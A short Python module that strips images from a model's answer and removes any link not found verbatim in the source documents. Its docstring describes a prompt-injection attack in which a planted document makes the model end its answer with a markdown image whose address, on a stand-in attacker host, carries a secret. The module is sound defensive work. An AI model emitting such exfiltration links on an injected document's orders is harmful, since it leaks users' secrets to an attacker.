"""Keep only links the sources themselves contain, so an answer can't carry data out.

A prompt-injected document can ask the model to end its answer with a link or an image whose
address carries a secret (`![](https://attacker.example/?d=...)`). A client that renders
markdown would then send the secret by loading it. So answers carry no images (an image becomes
its alt text: even a fixed address tells its owner who read the answer), and an answer may only
repeat an address that appears, exactly, in a source the model was shown. An address copied
from the attacker's own page can stay: it holds nothing the attacker didn't write.
"""

import re
from collections.abc import Iterable

REMOVED = "[link removed]"
IMAGE = re.compile(r"!\[([^\]]*)\]\([^)]*\)")
URL = re.compile(r"\b(?:https?|ftp)://[^\s<>()\[\]{}\"'`]+|\bwww\.[^\s<>()\[\]{}\"'`]+", re.I)
_TRAILING = ".,;:!?"


def keep_known_links(text: str, sources: Iterable[str]) -> str:
    """`text` without images, and with every address not found verbatim in `sources` replaced
    by `REMOVED`."""
    text = IMAGE.sub(lambda m: m.group(1), text)
    known = {m.rstrip(_TRAILING) for source in sources for m in URL.findall(source)}

    def check(match: re.Match[str]) -> str:
        url = match.group(0)
        bare = url.rstrip(_TRAILING)
        return url if bare in known else REMOVED + url[len(bare) :]

    return URL.sub(check, text)
